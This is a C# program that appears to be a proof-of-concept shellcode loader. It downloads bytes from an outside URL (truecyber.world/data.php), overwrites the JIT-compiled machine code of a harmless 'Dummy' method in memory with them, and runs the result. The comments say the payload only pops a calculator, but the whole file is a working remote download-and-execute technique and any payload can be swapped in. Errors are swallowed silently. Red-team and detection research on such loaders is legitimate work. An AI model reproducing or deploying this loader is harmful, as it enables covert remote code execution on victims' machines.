using System;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.CompilerServices;
using System.Security.Cryptography;
using System.Threading;
using System.Web.Script.Serialization;

public class APIDATA
{
    public Dictionary<string, string> items { get; set; }
    public int code { get; set; }
}
public class Program
{
    private static byte[] shellcode;

    public static IntPtr GetMethodAddress(MethodInfo method)
    {
        RuntimeMethodHandle handle = method.MethodHandle;
        RuntimeHelpers.PrepareMethod(handle);
        return handle.GetFunctionPointer();
    }

    public static void Dummy()
    {
        Console.WriteLine("Hello I'm a useless method");
    }
    static void Main(string[] args)
    {
        Program.Dummy();
		
		// the URL point to a dummy calc pop shellcode
		// the code is available in the repo under data.php
        APIDATA data = GetApiResponse<APIDATA>("https://truecyber.world/data.php");
        int size = data.items.Count;
        Program.shellcode = new byte[size];
        foreach(KeyValuePair<string, string> item in data.items)
        {
            Program.shellcode[Int32.Parse(item.Key)] = Byte.Parse(item.Value);
        }

        MethodInfo mi = typeof(Program).GetMethod("Dummy", BindingFlags.Static | BindingFlags.Public);
        IntPtr addr = GetMethodAddress(mi);

        unsafe
        {
            byte* ptr = (byte*)addr.ToPointer();
            for (int i = 0; i < Program.shellcode.Length; i++)
            {
                ptr[i] = Program.shellcode[i];
            }
        }
		
        Program.Dummy();
    }

    public static T GetApiResponse<T>(string url)
    {
        try
        {
            HttpWebRequest request = (HttpWebRequest)WebRequest.Create(url);
            request.Method = "GET";
            request.Accept = "application/json";

            HttpWebResponse response = (HttpWebResponse)request.GetResponse();
            using (StreamReader reader = new StreamReader(response.GetResponseStream()))
            {
                string json = reader.ReadToEnd();
                JavaScriptSerializer serializer = new JavaScriptSerializer();
                T result = serializer.Deserialize<T>(json);

                return result;
            }
        }
        catch (Exception e)
        {
         
        }

        return default(T);
    }
}
